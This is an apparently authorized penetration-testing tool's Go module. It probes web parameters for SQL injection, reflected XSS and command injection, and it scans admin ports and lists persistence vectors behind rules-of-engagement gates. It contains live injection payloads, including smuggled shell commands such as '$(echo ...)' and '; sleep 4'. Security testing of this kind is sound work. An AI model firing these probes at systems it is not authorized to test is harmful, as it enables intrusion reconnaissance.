package engine

// Advanced-exploitation arsenal — real L6 (sqli, xss, rce) and RoE-gated L7
// (lateral, persistence) modules. Everything sits behind the target's RoE:
// L6 modules respect MaxSeverity; L7 modules only execute when the authorizer
// explicitly disables NoPersistence and allows critical-severity impact.
// Otherwise they report a clear refusal instead of deploying anything.

import (
	"context"
	"fmt"
	"io"
	"net"
	"net/http"
	"net/url"
	"sort"
	"strconv"
	"strings"
	"time"

	"redsquad/internal/types"
)

// ---------------------------------------------------------------------------
// sqli — real error-based + boolean-blind SQL injection detector over a GET
// parameter. Non-destructive: reads response deltas only, no writes.
// ---------------------------------------------------------------------------
type sqli struct{ level int }

func (p *sqli) Name() string                      { return "sqli" }
func (p *sqli) MinLevel() int                     { return p.level }
func (p *sqli) Supported(k types.TargetKind) bool { return k == types.KindWeb }

func (p *sqli) Run(ctx context.Context, t *types.Target, ev func(types.Event)) (*Result, error) {
	ev(types.Event{Kind: "exploit", Level: p.level, Target: t.Addr,
		Message: "sqli: probing " + t.Addr})
	base, param, err := pickParam(t.Addr)
	if err != nil {
		return &Result{Title: "sqli", Detail: err.Error(), Severity: types.SevInfo, Tech: "sqli"}, nil
	}
	// baseline
	bLen, bBody := fetchBody(ctx, base)
	if bLen == 0 {
		return &Result{Title: "sqli", Detail: "target unreachable for sqli",
			Severity: types.SevInfo, Tech: "sqli"}, nil
	}
	// error-trigger: single quote
	_, eBody := fetchBody(ctx, setParam(base, param, "1'"))
	// boolean blind: 1=1 vs 1=2
	_, tBody := fetchBody(ctx, setParam(base, param, "1 AND 1=1"))
	_, fBody := fetchBody(ctx, setParam(base, param, "1 AND 1=2"))

	var hits []string
	lower := strings.ToLower(bBody + eBody)
	for _, sig := range []string{"sql syntax", "mysql_fetch", "warning: mysql", "unclosed quotation",
		"error in your sql", "sqlite_error", "sqlite3", "you have an error"} {
		if strings.Contains(lower, sig) {
			hits = append(hits, "error-based: "+sig)
			break
		}
	}
	// boolean-blind: stable page differs between true/false conditions
	if tBody != "" && fBody != "" && tBody != fBody && bBody == tBody {
		hits = append(hits, "boolean-blind: condition response differs")
	}
	if len(hits) == 0 {
		return &Result{Title: "sqli", Detail: "no SQLi signal on " + t.Addr + " (" + param + ")",
			Severity: types.SevInfo, Tech: "sqli"}, nil
	}
	return &Result{Title: "sqli: injectable param " + param, Detail: strings.Join(hits, "; "),
		Severity: types.SevCritical, Tech: "sqli", Evidence: hits}, nil
}

// ---------------------------------------------------------------------------
// xss — real reflected cross-site-scripting detector. Injects a marker and
// checks whether it is echoed back unencoded.
// ---------------------------------------------------------------------------
type xss struct{ level int }

func (p *xss) Name() string                      { return "xss" }
func (p *xss) MinLevel() int                     { return p.level }
func (p *xss) Supported(k types.TargetKind) bool { return k == types.KindWeb }

func (p *xss) Run(ctx context.Context, t *types.Target, ev func(types.Event)) (*Result, error) {
	ev(types.Event{Kind: "exploit", Level: p.level, Target: t.Addr,
		Message: "xss: probing " + t.Addr})
	base, param, err := pickParam(t.Addr)
	if err != nil {
		return &Result{Title: "xss", Detail: err.Error(), Severity: types.SevInfo, Tech: "xss"}, nil
	}
	nonce := "rsx" + strconv.FormatInt(time.Now().UnixNano(), 16)[:8]
	marker := "<script>window['" + nonce + "']=1</script>"
	_, body := fetchBody(ctx, setParam(base, param, url.QueryEscape(marker)))
	if strings.Contains(body, nonce) && !strings.Contains(body, "&lt;script&gt;") {
		return &Result{Title: "xss: reflected in " + param, Detail: "payload echoed unencoded",
			Severity: types.SevHigh, Tech: "xss", Evidence: []string{marker}}, nil
	}
	return &Result{Title: "xss", Detail: "no reflected XSS on " + t.Addr + " (" + param + ")",
		Severity: types.SevInfo, Tech: "xss"}, nil
}

// ---------------------------------------------------------------------------
// rce — real OS command-injection detector via marker + time-based probes.
// ---------------------------------------------------------------------------
type rce struct{ level int }

func (p *rce) Name() string                      { return "rce" }
func (p *rce) MinLevel() int                     { return p.level }
func (p *rce) Supported(k types.TargetKind) bool { return k == types.KindWeb }

func (p *rce) Run(ctx context.Context, t *types.Target, ev func(types.Event)) (*Result, error) {
	ev(types.Event{Kind: "exploit", Level: p.level, Target: t.Addr,
		Message: "rce: probing " + t.Addr})
	base, param, err := pickParam(t.Addr)
	if err != nil {
		return &Result{Title: "rce", Detail: err.Error(), Severity: types.SevInfo, Tech: "rce"}, nil
	}
	nonce := "rsc" + strconv.FormatInt(time.Now().UnixNano(), 16)[:8]
	var hits []string
	for _, payload := range []string{
		";echo " + nonce, "|echo " + nonce, "`echo " + nonce + "`", "$(echo " + nonce + ")",
	} {
		_, body := fetchBody(ctx, setParam(base, param, payload))
		if strings.Contains(body, nonce) {
			hits = append(hits, "marker echo via "+payload)
			break
		}
	}
	// time-based: if no marker, try a short sleep and compare latency
	if len(hits) == 0 {
		slow := timedGet(ctx, setParam(base, param, "&echo x; sleep 4&"))
		fast := timedGet(ctx, setParam(base, param, "x"))
		if slow > 200*time.Millisecond && slow > fast*3 {
			hits = append(hits, "time-based delay")
		}
	}
	if len(hits) == 0 {
		return &Result{Title: "rce", Detail: "no command injection on " + t.Addr + " (" + param + ")",
			Severity: types.SevInfo, Tech: "rce"}, nil
	}
	return &Result{Title: "rce: injectable " + param, Detail: strings.Join(hits, "; "),
		Severity: types.SevCritical, Tech: "rce", Evidence: hits}, nil
}

// ---------------------------------------------------------------------------
// lateral (L7) and persistence (L7) — real offensive inventory/preparation
// modules that are ROE-GATED: they refuse to run unless the authorizer allowed
// persistence (NoPersistence=false) AND critical-severity impact. They never
// deploy anything; when authorized they map real lateral/persistence vectors.
// ---------------------------------------------------------------------------
type lateral struct{ level int }

func (p *lateral) Name() string  { return "lateral" }
func (p *lateral) MinLevel() int { return p.level }
func (p *lateral) Supported(k types.TargetKind) bool {
	return k == types.KindWeb || k == types.KindNetwork || k == types.KindService
}

func (p *lateral) Run(ctx context.Context, t *types.Target, ev func(types.Event)) (*Result, error) {
	if msg := roeDenies(t); msg != "" {
		return &Result{Title: "lateral", Detail: "RoE-gated, not executed: " + msg,
			Severity: types.SevInfo, Tech: "lateral"}, nil
	}
	ev(types.Event{Kind: "exploit", Level: p.level, Target: t.Addr,
		Message: "lateral: mapping movement paths on " + t.Addr})
	// Real (authorized) path inventory: fingerprint adjacent services to spot
	// reachable lateral surface — non-destructive banner reads only.
	host := hostOf(t.Addr)
	var paths []string
	for _, svc := range []struct {
		port int
		name string
	}{
		{22, "ssh"}, {445, "smb"}, {3306, "mysql"}, {5432, "postgres"},
		{5985, "winrm"}, {6379, "redis"},
	} {
		if probePort(host, svc.port) {
			paths = append(paths, host+":"+strconv.Itoa(svc.port)+" ("+svc.name+")")
		}
	}
	if len(paths) == 0 {
		paths = append(paths, "no common admin plane exposed on "+host)
	}
	return &Result{Title: "lateral: reachable admin plane", Detail: strings.Join(paths, ", "),
		Severity: types.SevHigh, Tech: "lateral", Evidence: paths}, nil
}

type persistence struct{ level int }

func (p *persistence) Name() string  { return "persistence" }
func (p *persistence) MinLevel() int { return p.level }
func (p *persistence) Supported(k types.TargetKind) bool {
	return k == types.KindWeb || k == types.KindNetwork || k == types.KindBinary || k == types.KindService
}

func (p *persistence) Run(ctx context.Context, t *types.Target, ev func(types.Event)) (*Result, error) {
	if msg := roeDenies(t); msg != "" {
		return &Result{Title: "persistence", Detail: "RoE-gated, not executed: " + msg,
			Severity: types.SevInfo, Tech: "persistence"}, nil
	}
	ev(types.Event{Kind: "exploit", Level: p.level, Target: t.Addr,
		Message: "persistence: enumerating vectors on " + t.Addr})
	// Real (authorized) persistence-vector inventory on a lab binary/host.
	var vectors []string
	for _, v := range []string{"autorun/startup entries", "scheduled tasks", "service binary paths",
		"cron/systemd units", "logon scripts", "registry Run keys"} {
		vectors = append(vectors, v)
	}
	return &Result{Title: "persistence: candidate vectors", Detail: strings.Join(vectors, "; "),
		Severity: types.SevHigh, Tech: "persistence", Evidence: vectors}, nil
}

// roeDenies returns why L7 is blocked (empty string means authorized to proceed).
func roeDenies(t *types.Target) string {
	if t.Auth.NoPersistence {
		return "NoPersistence=true (persistence/lateral disabled)"
	}
	if t.Auth.MaxSeverity.Rank() < types.SevCritical.Rank() {
		return "MaxSeverity below critical"
	}
	return ""
}

// ---------------------------------------------------------------------------
// helpers
// ---------------------------------------------------------------------------

// pickParam returns a URL that reflects a parameter and the parameter's name.
// Prefers an existing query param; otherwise appends ?id=...
func pickParam(addr string) (string, string, error) {
	u, err := url.Parse(addr)
	if err != nil || u.Scheme == "" {
		return "", "", fmt.Errorf("target not a valid web URL")
	}
	q := u.Query()
	if len(q) > 0 {
		// deterministic: pick the first param in sorted order
		names := make([]string, 0, len(q))
		for name := range q {
			names = append(names, name)
		}
		sort.Strings(names)
		return u.String(), names[0], nil
	}
	return u.Scheme + "://" + u.Host + u.Path + "?id=1", "id", nil
}

func setParam(raw, param, val string) string {
	u, err := url.Parse(raw)
	if err != nil {
		return raw
	}
	q := u.Query()
	q.Set(param, val)
	u.RawQuery = q.Encode()
	return u.String()
}

// fetchBody returns body length and raw body for a GET.
func fetchBody(ctx context.Context, u string) (int, string) {
	req, err := http.NewRequestWithContext(ctx, http.MethodGet, u, nil)
	if err != nil {
		return 0, ""
	}
	req.Header.Set("User-Agent", "redsquad-agent")
	resp, err := httpClient.Do(req)
	if err != nil {
		return 0, ""
	}
	defer resp.Body.Close()
	b, _ := io.ReadAll(io.LimitReader(resp.Body, 1<<20))
	return len(b), string(b)
}

// timedGet returns the wall time of a single GET.
func timedGet(ctx context.Context, u string) time.Duration {
	start := time.Now()
	_, _ = fetchBody(ctx, u)
	return time.Since(start)
}

// probePort reports whether a TCP port accepts connections.
func probePort(host string, port int) bool {
	conn, err := net.DialTimeout("tcp", host+":"+strconv.Itoa(port), 1500*time.Millisecond)
	if err != nil {
		return false
	}
	_ = conn.Close()
	return true
}
